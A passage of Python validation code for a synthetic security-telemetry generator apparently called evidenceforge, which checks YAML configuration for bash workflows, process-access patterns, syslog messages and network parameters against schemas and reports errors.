            max_rate = typo_model.get("max_rate", 0.08)
            correction_probability = typo_model.get("correction_probability", 0.85)
            short_history_threshold = typo_model.get("short_history_threshold", 8)
            short_history_max_typos = typo_model.get("short_history_max_typos", 1)
            for field_name, value in {
                "max_rate": max_rate,
                "correction_probability": correction_probability,
            }.items():
                if not isinstance(value, int | float) or not 0 <= float(value) <= 1:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "bash_commands.yaml",
                            f"typo_model.{field_name} must be a number between 0 and 1",
                        )
                    )
            for field_name, value in {
                "short_history_threshold": short_history_threshold,
                "short_history_max_typos": short_history_max_typos,
            }.items():
                if not isinstance(value, int) or value < 0:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "bash_commands.yaml",
                            f"typo_model.{field_name} must be a non-negative integer",
                        )
                    )
        package_manager_model = bash_data.get("package_manager_model", {})
        if package_manager_model and not isinstance(package_manager_model, dict):
            result.issues.append(
                Issue("ERROR", "bash_commands.yaml", "package_manager_model must be a mapping")
            )
        elif isinstance(package_manager_model, dict):
            families = package_manager_model.get("families", {})
            if not isinstance(families, dict) or not families:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "bash_commands.yaml",
                        "package_manager_model.families must be a non-empty mapping",
                    )
                )
            else:
                seen_prefixes: dict[str, str] = {}
                for family_name, family_config in families.items():
                    if not isinstance(family_config, dict):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "bash_commands.yaml",
                                f"package_manager_model.families.{family_name} must be a mapping",
                            )
                        )
                        continue
                    for field_name in ("os_keywords", "command_prefixes"):
                        values = family_config.get(field_name)
                        if (
                            not isinstance(values, list)
                            or not values
                            or not all(isinstance(value, str) and value.strip() for value in values)
                        ):
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "bash_commands.yaml",
                                    "package_manager_model.families."
                                    f"{family_name}.{field_name} must be a non-empty "
                                    "list of strings",
                                )
                            )
                    prefixes = family_config.get("command_prefixes", [])
                    if isinstance(prefixes, list):
                        for prefix in prefixes:
                            if not isinstance(prefix, str) or not prefix.strip():
                                continue
                            normalized = prefix.strip().lower()
                            owner = seen_prefixes.get(normalized)
                            if owner and owner != str(family_name):
                                result.issues.append(
                                    Issue(
                                        "ERROR",
                                        "bash_commands.yaml",
                                        f"package-manager command prefix {prefix!r} belongs to "
                                        f"both {owner!r} and {family_name!r}",
                                    )
                                )
                            seen_prefixes[normalized] = str(family_name)
        for role_key in bash_data:
            if role_key in _BASH_SPECIAL_KEYS:
                continue
            if role_key not in persona_names:
                result.issues.append(
                    Issue(
                        "INFO",
                        "bash_commands.yaml",
                        f'Role "{role_key}" has no matching persona — these commands will never be generated',
                    )
                )
        workflow_model = bash_data.get("workflow_model", {})
        if workflow_model and not isinstance(workflow_model, dict):
            result.issues.append(
                Issue("ERROR", "bash_commands.yaml", "workflow_model must be a mapping")
            )
        elif isinstance(workflow_model, dict):
            selection_probability = workflow_model.get("selection_probability", 0.65)
            if (
                not isinstance(selection_probability, int | float)
                or not 0 <= float(selection_probability) <= 1
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "bash_commands.yaml",
                        "workflow_model.selection_probability must be a number between 0 and 1",
                    )
                )
        workflows = bash_data.get("workflows", {})
        if workflows and not isinstance(workflows, dict):
            result.issues.append(
                Issue("ERROR", "bash_commands.yaml", "workflows must be a mapping")
            )
        elif isinstance(workflows, dict):
            valid_workflow_roles = set(persona_names) | _BASH_SPECIAL_KEYS
            for role_key, role_workflows in workflows.items():
                if role_key not in valid_workflow_roles:
                    result.issues.append(
                        Issue(
                            "INFO",
                            "bash_commands.yaml",
                            f'Workflow role "{role_key}" has no matching persona or role mapping',
                        )
                    )
                if not isinstance(role_workflows, list):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "bash_commands.yaml",
                            f"workflows.{role_key} must be a list",
                        )
                    )
                    continue
                for index, workflow in enumerate(role_workflows, start=1):
                    if not isinstance(workflow, dict):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "bash_commands.yaml",
                                f"workflows.{role_key}[{index}] must be a mapping",
                            )
                        )
                        continue
                    weight = workflow.get("weight", 1)
                    if not isinstance(weight, int | float) or float(weight) <= 0:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "bash_commands.yaml",
                                f"workflows.{role_key}[{index}].weight must be a positive number",
                            )
                        )
                    steps = workflow.get("steps")
                    if not isinstance(steps, list) or not steps:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "bash_commands.yaml",
                                f"workflows.{role_key}[{index}].steps must be a non-empty list",
                            )
                        )
                        continue
                    for step_index, step in enumerate(steps, start=1):
                        if isinstance(step, str):
                            if not step.strip():
                                result.issues.append(
                                    Issue(
                                        "ERROR",
                                        "bash_commands.yaml",
                                        f"workflows.{role_key}[{index}].steps[{step_index}] must not be empty",
                                    )
                                )
                            continue
                        if not isinstance(step, list) or not step:
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "bash_commands.yaml",
                                    f"workflows.{role_key}[{index}].steps[{step_index}] must be a command string or non-empty list",
                                )
                            )
                            continue
                        for option_index, option in enumerate(step, start=1):
                            if not isinstance(option, str) or not option.strip():
                                result.issues.append(
                                    Issue(
                                        "ERROR",
                                        "bash_commands.yaml",
                                        f"workflows.{role_key}[{index}].steps[{step_index}][{option_index}] must be a non-empty string",
                                    )
                                )


def _validate_evaluation_rules(
    *,
    evaluation_dir: Path,
    formats_dir: Path,
    result: ValidationResult,
) -> None:
    """Validate evaluation rules in the established diagnostic order."""
    # --- Checks 26-27: Evaluation Rule Integrity ---
    format_names = {f.stem for f in formats_dir.glob("*.yaml")}
    format_fields: dict[str, set[str]] = {}
    for fmt_file in formats_dir.glob("*.yaml"):
        fmt_data, _ = _safe_load_yaml(fmt_file)
        if fmt_data:
            fields = set()
            # Top-level fields
            for f in fmt_data.get("fields", []):
                if isinstance(f, dict) and "name" in f:
                    fields.add(f["name"])
            # Per-EventID variant fields (e.g., windows_event_security)
            for variant in fmt_data.get("variants", []):
                for f in variant.get("fields", []):
                    if isinstance(f, dict) and "name" in f:
                        fields.add(f["name"])
            format_fields[fmt_file.stem] = fields

    for eval_file in evaluation_dir.glob("*.yaml"):
        eval_data, err = _safe_load_yaml(eval_file)
        if err or not eval_data:
            continue

        if eval_file.stem in {
            "thresholds",
            "timing_bounds",
            "cross_source_pairs",
            "ground_truth_contracts",
        }:
            # These files use non-format-keyed schemas; skip format-key validation
            continue

        if eval_file.stem == "causal_pairs":
            # causal_pairs has a different structure
            for pair in eval_data.get("pairs", []):
                for direction in ["before", "after"]:
                    fmt = pair.get(direction, {}).get("format", "")
                    if fmt and fmt not in format_names:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                eval_file.name,
                                f'Causal pair references unknown format "{fmt}"',
                            )
                        )
        else:
            # co_occurrence and distributions are keyed by format name
            for fmt_key in eval_data:
                # Check 27: Invalid format references
                if fmt_key not in format_names:
                    result.issues.append(
                        Issue(
                            "ERROR", eval_file.name, f'Rules under unknown format key "{fmt_key}"'
                        )
                    )
                    continue

                # Check 26: Invalid field references
                known_fields = format_fields.get(fmt_key, set())
                if not known_fields:
                    continue

                rules = eval_data[fmt_key]
                if isinstance(rules, list):
                    for rule in rules:
                        # co_occurrence rules reference fields in condition and checks
                        for check_field in _extract_field_refs(rule):
                            if check_field not in known_fields:
                                result.issues.append(
                                    Issue(
                                        "WARNING",
                                        eval_file.name,
                                        f'Rule references field "{check_field}" not in {fmt_key} format',
                                    )
                                )


def _validate_merged_schemas(
    *,
    all_merged_personas: list[dict[str, Any]],
    apps: list[dict[str, Any]],
    auth_noise_data: dict[str, Any],
    calltrace_config: dict[str, Any],
    command_parameter_pools_data: dict[str, Any],
    create_remote_thread_config: dict[str, Any],
    create_remote_thread_data: dict[str, Any],
    domains: list[dict[str, Any]],
    email_background_data: dict[str, Any],
    endpoint_noise_data: dict[str, Any],
    external_actor_profiles_data: dict[str, Any],
    host_activity_profiles_data: dict[str, Any],
    mail_public_identities_data: dict[str, Any],
    observation_profiles_data: dict[str, Any],
    process_access_data: dict[str, Any],
    process_net_data: dict[str, Any],
    proxy_ua_data: dict[str, Any],
    public_dns_profiles_data: dict[str, Any],
    public_identity_profiles_data: dict[str, Any],
    result: ValidationResult,
    spawn_data: dict[str, Any],
    suspicious_benign_data: dict[str, Any],
    sys_proc_data: dict[str, Any],
    traffic_data: dict[str, Any],
    windows_auth_data: dict[str, Any],
) -> None:
    """Collect family checks, then validate their entries in diagnostic order.

    Family-specific issues deliberately precede deferred entry-schema issues.
    Keep collectors in order and deduplicate only in the outer validation owner;
    test_merged_family_diagnostics_precede_deferred_schemas_and_deduplicate pins this contract.
    """
    # --- Schema validation: validate merged entries against Pydantic models ---
    from evidenceforge.config.schemas import (
        ApplicationEntry,
        AuthNoiseConfig,
        BeaconProfilesConfig,
        CommandParameterPoolsConfig,
        ConnectionEntry,
        DnsEntry,
        EdrFileSideEffectProfile,
        EdrInstalledSoftwareProduct,
        EmailBackgroundConfig,
        EndpointNoiseConfig,
        ExternalActorProfilesConfig,
        HostActivityProfilesConfig,
        HttpFileProfilesConfig,
        KerberosRealismConfig,
        MailPublicIdentitiesConfig,
        ObservationProfilesConfig,
        PersonaEntry,
        ProcessNetworkEntry,
        ProxyUserAgentOverrideEntry,
        PublicDnsProfilesConfig,
        PublicIdentityProfilesConfig,
        SpawnRuleEntry,
        SuspiciousBenignConfig,
        SystemdScheduleEntry,
        TlsIssuerEntry,
        TlsRealismConfig,
        WindowsAuthRealismConfig,
        validate_entry,
    )

    schema_checks: list[SchemaCheck] = [
        (domains, DnsEntry, "dns_registry.yaml"),
        (apps, ApplicationEntry, "application_catalog.yaml"),
        (all_merged_personas, PersonaEntry, "personas"),
        ([email_background_data], EmailBackgroundConfig, "email_background.yaml"),
        (
            [public_identity_profiles_data],
            PublicIdentityProfilesConfig,
            "public_identity_profiles.yaml",
        ),
        ([mail_public_identities_data], MailPublicIdentitiesConfig, "mail_public_identities.yaml"),
        (
            [external_actor_profiles_data],
            ExternalActorProfilesConfig,
            "external_actor_profiles.yaml",
        ),
        ([suspicious_benign_data], SuspiciousBenignConfig, "suspicious_benign.yaml"),
        (
            [command_parameter_pools_data],
            CommandParameterPoolsConfig,
            "command_parameter_pools.yaml",
        ),
    ]

    _collect_system_process_schema_checks(
        result=result,
        schema_checks=schema_checks,
        sys_proc_data=sys_proc_data,
    )

    # process_network_map.yaml
    if isinstance(process_net_data, list):
        schema_checks.append((process_net_data, ProcessNetworkEntry, "process_network_map.yaml"))

    _collect_process_access_schema_checks(
        result=result,
        schema_checks=schema_checks,
        process_access_data=process_access_data,
        calltrace_config=calltrace_config,
        create_remote_thread_data=create_remote_thread_data,
        create_remote_thread_config=create_remote_thread_config,
    )

    from evidenceforge.generation.activity.edr_pools import load_edr_pools

    edr_pools_data = load_edr_pools()
    if edr_pools_data:
        _validate_edr_file_path_pools(result, edr_pools_data)
        _validate_registry_mru_filenames(result, edr_pools_data)
        schema_checks.append(
            (
                edr_pools_data.get("file_side_effect_profiles", []),
                EdrFileSideEffectProfile,
                "edr_pools.yaml (file_side_effect_profiles)",
            )
        )
        schema_checks.append(
            (
                edr_pools_data.get("installed_software_products", []),
                EdrInstalledSoftwareProduct,
                "edr_pools.yaml (installed_software_products)",
            )
        )
    if endpoint_noise_data:
        schema_checks.append(([endpoint_noise_data], EndpointNoiseConfig, "endpoint_noise.yaml"))
    if observation_profiles_data:
        schema_checks.append(
            ([observation_profiles_data], ObservationProfilesConfig, "observation_profiles.yaml")
        )
    if host_activity_profiles_data:
        schema_checks.append(
            (
                [host_activity_profiles_data],
                HostActivityProfilesConfig,
                "host_activity_profiles.yaml",
            )
        )

    # traffic_profiles.yaml: connection entries
    all_traffic_connection_entries = []
    for _rn, role_data in traffic_data.get("role_traffic", {}).items():
        if isinstance(role_data, dict):
            for direction in ["outbound", "inbound"]:
                all_traffic_connection_entries.extend(role_data.get(direction, []))
    for _pn, persona_entries in traffic_data.get("persona_traffic", {}).items():
        if isinstance(persona_entries, dict):
            for direction in ["outbound", "inbound"]:
                all_traffic_connection_entries.extend(persona_entries.get(direction, []))
        elif isinstance(persona_entries, list):
            all_traffic_connection_entries.extend(persona_entries)
    schema_checks.append((all_traffic_connection_entries, ConnectionEntry, "traffic_profiles.yaml"))

    # spawn_rules.yaml: spawn rule entries
    all_spawn_entries = []
    for os_rules in [spawn_data.get(platform, {}) for platform in ("windows", "linux", "macos")]:
        for _parent, parent_data in os_rules.items():
            if isinstance(parent_data, dict):
                all_spawn_entries.append(parent_data)
    schema_checks.append((all_spawn_entries, SpawnRuleEntry, "spawn_rules.yaml"))

    # tls_issuers.yaml
    from evidenceforge.generation.activity.tls_issuers import load_tls_issuers

    tls_data = load_tls_issuers()
    if tls_data:
        schema_checks.append((tls_data.get("issuers", []), TlsIssuerEntry, "tls_issuers.yaml"))
        _validate_tls_issuer_overrides(result, tls_data)

    # tls_realism.yaml
    from evidenceforge.generation.activity.tls_realism import load_tls_realism

    tls_realism_data = load_tls_realism()
    if tls_realism_data:
        schema_checks.append(([tls_realism_data], TlsRealismConfig, "tls_realism.yaml"))

    # public_dns_profiles.yaml
    if public_dns_profiles_data:
        schema_checks.append(
            ([public_dns_profiles_data], PublicDnsProfilesConfig, "public_dns_profiles.yaml")
        )

    # kerberos_realism.yaml
    from evidenceforge.generation.activity.kerberos_realism import load_kerberos_realism

    kerberos_realism_data = load_kerberos_realism()
    if kerberos_realism_data:
        schema_checks.append(
            ([kerberos_realism_data], KerberosRealismConfig, "kerberos_realism.yaml")
        )

    # http_file_profiles.yaml
    from evidenceforge.generation.activity.http_file_profiles import load_http_file_profiles

    http_file_profile_data = load_http_file_profiles()
    if http_file_profile_data:
        schema_checks.append(
            ([http_file_profile_data], HttpFileProfilesConfig, "http_file_profiles.yaml")
        )

    _collect_syslog_schema_checks(
        result=result,
        schema_checks=schema_checks,
    )

    # systemd_schedules.yaml
    from evidenceforge.generation.engine.baseline import _load_systemd_schedules

    schedules = _load_systemd_schedules()
    if schedules:
        schema_checks.append((schedules, SystemdScheduleEntry, "systemd_schedules.yaml"))

    _collect_network_parameter_schema_checks(
        result=result,
        schema_checks=schema_checks,
    )

    err = validate_entry(windows_auth_data, WindowsAuthRealismConfig, "windows_auth_realism.yaml")
    if err:
        result.issues.append(Issue("ERROR", "windows_auth_realism.yaml", err))

    err = validate_entry(auth_noise_data, AuthNoiseConfig, "auth_noise.yaml")
    if err:
        result.issues.append(Issue("ERROR", "auth_noise.yaml", err))

    configured_parent_symbols: list[tuple[str, str]] = []
    for task in sys_proc_data.get("scheduled_tasks", []):
        if isinstance(task, dict):
            configured_parent_symbols.append(
                ("system_processes.yaml (scheduled_tasks)", str(task.get("parent") or ""))
            )
    for role, entries in sys_proc_data.get("system_services", {}).items():
        if not isinstance(entries, list):
            continue
        for entry in entries:
            if isinstance(entry, dict):
                configured_parent_symbols.append(
                    (
                        f"system_processes.yaml (system_services.{role})",
                        str(entry.get("parent") or ""),
                    )
                )
    delegation = auth_noise_data.get("service_account_delegation", {})
    for profile in delegation.get("caller_profiles", []):
        if not isinstance(profile, dict):
            continue
        for process in profile.get("processes", []):
            if isinstance(process, dict):
                configured_parent_symbols.append(
                    (
                        "auth_noise.yaml (service_account_delegation)",
                        str(process.get("parent_key") or "services"),
                    )
                )
    for source, parent_symbol in configured_parent_symbols:
        if parent_symbol not in WINDOWS_SEEDED_PARENT_SYMBOLS:
            result.issues.append(
                Issue(
                    "ERROR",
                    source,
                    f"unknown seeded Windows parent symbol {parent_symbol!r}",
                )
            )

    if isinstance(proxy_ua_data.get("domain_overrides"), dict):
        schema_checks.append(
            (
                list(proxy_ua_data.get("domain_overrides", {}).values()),
                ProxyUserAgentOverrideEntry,
                "proxy_user_agents.yaml (domain_overrides)",
            )
        )
    for proxy_scope in ("workstation", "server"):
        package_managers = proxy_ua_data.get(proxy_scope, {}).get("package_managers", {})
        if isinstance(package_managers, dict):
            schema_checks.append(
                (
                    list(package_managers.values()),
                    ProxyUserAgentOverrideEntry,
                    f"proxy_user_agents.yaml ({proxy_scope}.package_managers)",
                )
            )

    # Run all schema validations
    for entries, schema, file_name in schema_checks:
        if not isinstance(entries, list):
            continue
        for entry in entries:
            if not isinstance(entry, dict):
                continue
            err = validate_entry(entry, schema, file_name)
            if err:
                entry_id = (
                    entry.get("domain")
                    or entry.get("id")
                    or entry.get("name")
                    or entry.get("service")
                    or entry.get("app")
                    or entry.get("exe")
                    or "?"
                )
                result.issues.append(Issue("ERROR", file_name, f'Entry "{entry_id}": {err}'))

    from evidenceforge.config.beacon_profiles import load_beacon_profiles

    beacon_profiles_err = validate_entry(
        load_beacon_profiles(),
        BeaconProfilesConfig,
        "beacon_profiles.yaml",
    )
    if beacon_profiles_err:
        result.issues.append(Issue("ERROR", "beacon_profiles.yaml", beacon_profiles_err))

    # Deduplicate issues (some checks may flag the same thing multiple times)


def _collect_system_process_schema_checks(
    result: ValidationResult,
    schema_checks: list[SchemaCheck],
    sys_proc_data: dict[str, Any],
) -> None:
    """Check platform policy now and append entry schemas for the later ordered validation pass."""
    from evidenceforge.config.schemas import (
        LinuxConsolePolicy,
        LoadedModuleEntry,
        ScheduledTaskEntry,
        SystemBinaryEntry,
        SystemServiceEntry,
    )

    # system_processes.yaml: scheduled_tasks, system_services, system_binaries
    if sys_proc_data:
        if sys_proc_data.get("linux_console") is not None:
            schema_checks.append(
                (
                    [sys_proc_data["linux_console"]],
                    LinuxConsolePolicy,
                    "system_processes.yaml (linux_console)",
                )
            )
        schema_checks.append(
            (
                sys_proc_data.get("scheduled_tasks", []),
                ScheduledTaskEntry,
                "system_processes.yaml (scheduled_tasks)",
            )
        )
        common_modules = (sys_proc_data.get("common_loaded_modules") or {}).get("windows", [])
        if isinstance(common_modules, list):
            schema_checks.append(
                (
                    common_modules,
                    LoadedModuleEntry,
                    "system_processes.yaml (common_loaded_modules.windows)",
                )
            )
        for exe_name, modules in (sys_proc_data.get("process_loaded_modules") or {}).items():
            if isinstance(modules, list):
                schema_checks.append(
                    (
                        modules,
                        LoadedModuleEntry,
                        f"system_processes.yaml (process_loaded_modules.{exe_name})",
                    )
                )
        for role_name, role_entries in sys_proc_data.get("system_services", {}).items():
            if isinstance(role_entries, list):
                schema_checks.append(
                    (
                        role_entries,
                        SystemServiceEntry,
                        f"system_processes.yaml (system_services.{role_name})",
                    )
                )
        for os_name, os_binaries in sys_proc_data.get("system_binaries", {}).items():
            if isinstance(os_binaries, list):
                schema_checks.append(
                    (
                        os_binaries,
                        SystemBinaryEntry,
                        f"system_processes.yaml (system_binaries.{os_name})",
                    )
                )
        for role_name, role_entries in sys_proc_data.get("system_services", {}).items():
            if not isinstance(role_entries, list):
                continue
            for entry in role_entries:
                if not isinstance(entry, dict):
                    continue
                image = str(entry.get("image") or "")
                exe = image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1].lower()
                if exe in WINDOWS_BOOT_ONLY_PROCESS_EXES:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "system_processes.yaml",
                            f'Boot-only Windows process "{exe}" must be seeded at boot, not emitted as recurring system_services.{role_name}',
                        )
                    )
                if entry.get("singleton"):
                    parent = str(entry.get("parent") or "").lower()
                    if parent != "services":
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "system_processes.yaml",
                                f'Singleton Windows service "{exe}" in system_services.{role_name} must use parent "services"',
                            )
                        )
                    normalized_image = image.replace("/", "\\").lower()
                    if not normalized_image.startswith("c:\\") or "\\" not in normalized_image:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "system_processes.yaml",
                                f'Singleton Windows service "{exe}" in system_services.{role_name} must use a concrete Windows image path',
                            )
                        )


def _collect_process_access_schema_checks(
    result: ValidationResult,
    schema_checks: list[SchemaCheck],
    process_access_data: dict[str, Any],
    calltrace_config: dict[str, Any],
    create_remote_thread_data: dict[str, Any],
    create_remote_thread_config: dict[str, Any],
) -> None:
    """Validate process-access cross-references while retaining deferred entry-schema order."""
    from evidenceforge.config.schemas import (
        CallTracePatternEntry,
        CallTraceSourceFamilyEntry,
        CreateRemoteThreadNoiseConfig,
        CreateRemoteThreadPatternEntry,
        ProcessAccessPatternEntry,
        RemoteThreadStartLocationEntry,
    )

    # process_access_patterns.yaml
    if isinstance(process_access_data, list):
        schema_checks.append(
            (process_access_data, ProcessAccessPatternEntry, "process_access_patterns.yaml")
        )
    if isinstance(calltrace_config, dict):
        calltrace_patterns = calltrace_config.get("patterns", [])
        calltrace_families = calltrace_config.get("source_families", {})
        if isinstance(calltrace_patterns, list):
            schema_checks.append(
                (calltrace_patterns, CallTracePatternEntry, "calltrace_patterns.yaml patterns")
            )
        if isinstance(calltrace_families, dict):
            family_entries = [
                family for family in calltrace_families.values() if isinstance(family, dict)
            ]
            schema_checks.append(
                (
                    family_entries,
                    CallTraceSourceFamilyEntry,
                    "calltrace_patterns.yaml source_families",
                )
            )
            pattern_ids = {
                str(pattern.get("id"))
                for pattern in calltrace_patterns
                if isinstance(pattern, dict) and pattern.get("id")
            }
            for family_name, family_config in calltrace_families.items():
                if not isinstance(family_config, dict):
                    continue
                for pattern_id in family_config.get("pattern_ids", []):
                    if str(pattern_id) not in pattern_ids:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "calltrace_patterns.yaml",
                                (
                                    f'Source family "{family_name}" references unknown '
                                    f'pattern_id "{pattern_id}"'
                                ),
                            )
                        )
    if isinstance(create_remote_thread_data, list):
        schema_checks.append(
            (
                create_remote_thread_data,
                CreateRemoteThreadPatternEntry,
                "create_remote_thread_patterns.yaml",
            )
        )
    remote_thread_locations = []
    for locations in (create_remote_thread_config.get("start_locations") or {}).values():
        if isinstance(locations, list):
            remote_thread_locations.extend(locations)
    for override in (create_remote_thread_config.get("target_overrides") or {}).values():
        if isinstance(override, dict) and isinstance(override.get("start_locations"), list):
            remote_thread_locations.extend(override["start_locations"])
    schema_checks.append(
        (
            remote_thread_locations,
            RemoteThreadStartLocationEntry,
            "create_remote_thread_patterns.yaml start_locations",
        )
    )
    try:
        CreateRemoteThreadNoiseConfig.model_validate(
            create_remote_thread_config.get("baseline_noise", {})
        )
    except Exception as exc:  # noqa: BLE001
        result.issues.append(
            Issue(
                "ERROR",
                "create_remote_thread_patterns.yaml baseline_noise",
                f"invalid baseline_noise config: {exc}",
            )
        )


def _collect_syslog_schema_checks(
    result: ValidationResult,
    schema_checks: list[SchemaCheck],
) -> None:
    """Report syslog lifecycle and schedule diagnostics before deferred Pydantic checks."""
    from evidenceforge.config.schemas import (
        SyslogProgramEntry,
    )

    # extra_syslog_messages.yaml
    from evidenceforge.generation.activity.extra_syslog import load_extra_syslog_messages

    syslog_data = load_extra_syslog_messages()
    if syslog_data:
        schema_checks.append((syslog_data, SyslogProgramEntry, "extra_syslog_messages.yaml"))
        for entry in syslog_data:
            if not isinstance(entry, dict):
                continue
            app = str(entry.get("app") or "<unknown>")
            _VALID_SYSLOG_SYSTEM_TYPES = {"workstation", "server", "domain_controller"}
            system_types = entry.get("system_types", [])
            if not isinstance(system_types, list):
                system_types = []
            for system_type in system_types:
                if system_type not in _VALID_SYSLOG_SYSTEM_TYPES:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "extra_syslog_messages.yaml",
                            (
                                f'App "{app}" has invalid system_type "{system_type}" '
                                f"(valid: {sorted(_VALID_SYSLOG_SYSTEM_TYPES)})"
                            ),
                        )
                    )
            messages = entry.get("messages", [])
            if not isinstance(messages, list):
                messages = []
            params = entry.get("params")
            param_strings = (
                [
                    value
                    for values in params.values()
                    if isinstance(values, list)
                    for value in values
                    if isinstance(value, str)
                ]
                if isinstance(params, dict)
                else []
            )
            schedule_check_values = messages if app == "anacron" else messages + param_strings
            for message in messages:
                if not isinstance(message, str):
                    continue
                message_lower = message.lower()
                if not entry.get("transient") and any(
                    pattern in message_lower for pattern in RECURRING_SYSLOG_STARTUP_PATTERNS
                ):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "extra_syslog_messages.yaml",
                            f'Persistent app "{app}" has recurring startup banner "{message}"',
                        )
                    )
            for message in schedule_check_values:
                if not isinstance(message, str):
                    continue
                message_lower = message.lower()
                schedule_native_patterns = (
                    "apt.systemd.daily",
                    "cron.daily",
                    "cron.hourly",
                    "debian-sa1",
                    "logrotate /etc/logrotate.conf",
                    "update-motd-reboot-required",
                    "/tmp -xdev -type f -mtime",
                )
                if any(pattern in message_lower for pattern in schedule_native_patterns):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "extra_syslog_messages.yaml",
                            (
                                f'App "{app}" has schedule-native cron/systemd message '
                                f'"{message}"; use systemd_schedules.yaml or a '
                                "dedicated schedule-aware generator instead"
                            ),
                        )
                    )
                if app == "NetworkManager" and "state change:" in message:
                    transition = message.split("state change:", 1)[1].strip()
                    transition = transition.split("{", 1)[0].strip()
                    if "->" in transition:
                        before, after = [part.strip() for part in transition.split("->", 1)]
                        if before and after and before == after:
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "extra_syslog_messages.yaml",
                                    (
                                        "NetworkManager state transition must change states, "
                                        f'got "{message}"'
                                    ),
                                )
                            )


def _collect_network_parameter_schema_checks(
    result: ValidationResult,
    schema_checks: list[SchemaCheck],
) -> None:
    """Validate network parameter families at the original loader and diagnostic boundary."""
    from evidenceforge.config.schemas import (
        DatabasePayloadProfile,
        DnsTunnelRttConfig,
        HttpRequestPhaseConfig,
        HttpTransportFloorSlackConfig,
        NmapCommandProbeConfig,
        OuiEntry,
        ProtocolConfirmationConfig,
        PublicDnsResolverEntry,
        PublicNtpServerEntry,
        RdpPayloadBounds,
        SslHistoryEntry,
        TlsDetectionPhaseConfig,
        TransportHistoryEntry,
        validate_entry,
    )

    # network_params.yaml
    from evidenceforge.generation.activity.network_params import load_network_params

    net_params = load_network_params()
    if net_params:
        for family, names, model in (
            ("transport_histories", ("tcp", "udp"), TransportHistoryEntry),
            (
                "ssl_histories",
                ("tls12_full", "tls12_resumed", "tls13_full", "tls13_resumed", "failure"),
                SslHistoryEntry,
            ),
        ):
            profiles = net_params.get(family, {})
            for name in names:
                rows = profiles.get(name) if isinstance(profiles, dict) else None
                if not isinstance(rows, list) or not rows:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            f"network_params.yaml ({family}.{name})",
                            "expected a nonempty weighted history list",
                        )
                    )
                else:
                    schema_checks.append((rows, model, f"network_params.yaml ({family}.{name})"))
        err = validate_entry(
            net_params.get("http_transport_floor_slack", {}),
            HttpTransportFloorSlackConfig,
            "network_params.yaml (http_transport_floor_slack)",
        )
        if err:
            result.issues.append(
                Issue("ERROR", "network_params.yaml (http_transport_floor_slack)", err)
            )
        err = validate_entry(
            net_params.get("http_request_phase", {}),
            HttpRequestPhaseConfig,
            "network_params.yaml (http_request_phase)",
        )
        if err:
            result.issues.append(Issue("ERROR", "network_params.yaml (http_request_phase)", err))
        if "database_payload" in net_params:
            err = validate_entry(
                net_params["database_payload"],
                DatabasePayloadProfile,
                "network_params.yaml (database_payload)",
            )
            if err:
                result.issues.append(Issue("ERROR", "network_params.yaml (database_payload)", err))
        if "rdp_payload_bounds" in net_params:
            err = validate_entry(
                net_params["rdp_payload_bounds"],
                RdpPayloadBounds,
                "network_params.yaml (rdp_payload_bounds)",
            )
            if err:
                result.issues.append(
                    Issue("ERROR", "network_params.yaml (rdp_payload_bounds)", err)
                )
        if "tls_detection_phase" in net_params:
            err = validate_entry(
                net_params["tls_detection_phase"],
                TlsDetectionPhaseConfig,
                "network_params.yaml (tls_detection_phase)",
            )
            if err:
                result.issues.append(
                    Issue("ERROR", "network_params.yaml (tls_detection_phase)", err)
                )
        schema_checks.append((net_params.get("oui_prefixes", []), OuiEntry, "network_params.yaml"))
        schema_checks.append(
            (
                net_params.get("public_dns_resolvers", []),
                PublicDnsResolverEntry,
                "network_params.yaml (public_dns_resolvers)",
            )
        )
        schema_checks.append(
            (
                net_params.get("public_ntp_servers", []),
                PublicNtpServerEntry,
                "network_params.yaml (public_ntp_servers)",
            )
        )
        err = validate_entry(
            net_params.get("dns_tunnel_rtt", {}),
            DnsTunnelRttConfig,
            "network_params.yaml (dns_tunnel_rtt)",
        )
        if err:
            result.issues.append(Issue("ERROR", "network_params.yaml (dns_tunnel_rtt)", err))
        err = validate_entry(
            net_params.get("nmap_command_probe", {}),
            NmapCommandProbeConfig,
            "network_params.yaml (nmap_command_probe)",
        )
        if err:
            result.issues.append(Issue("ERROR", "network_params.yaml (nmap_command_probe)", err))
        err = validate_entry(
            net_params.get("protocol_confirmation", {}),
            ProtocolConfirmationConfig,
            "network_params.yaml (protocol_confirmation)",
        )
        if err:
            result.issues.append(Issue("ERROR", "network_params.yaml (protocol_confirmation)", err))
        _validate_dns_tunnel_parameters(
            result=result,
            net_params=net_params,
            schema_checks=schema_checks,
        )
        _validate_external_scanner_parameters(
            result=result,
            net_params=net_params,
            schema_checks=schema_checks,
        )
        _validate_dns_response_code_weights(
            result=result,
            net_params=net_params,
        )
        _validate_proxy_connect_status_messages(
            result=result,
            net_params=net_params,
        )


def _configured_entry_weight_total(entries: Iterable[object]) -> float:
    """Sum admitted numeric weights in input order; family validators own diagnostics."""
    total = 0.0
    for entry in entries:
        if not isinstance(entry, dict):
            continue
        weight = entry.get("weight", 1.0)
        if not isinstance(weight, int | float):
            continue
        total += float(weight)
    return total


def _validate_dns_tunnel_parameters(
    result: ValidationResult,
    net_params: dict[str, Any],
    schema_checks: list[SchemaCheck],
) -> None:
    """Check tunnel templates and TTL weights without reordering their deferred schema entries."""
    from evidenceforge.config.schemas import (
        DnsTunnelTtlEntry,
    )

    templates = net_params.get("dns_tunnel_response_templates", [])
    if not isinstance(templates, list) or not templates:
        result.issues.append(
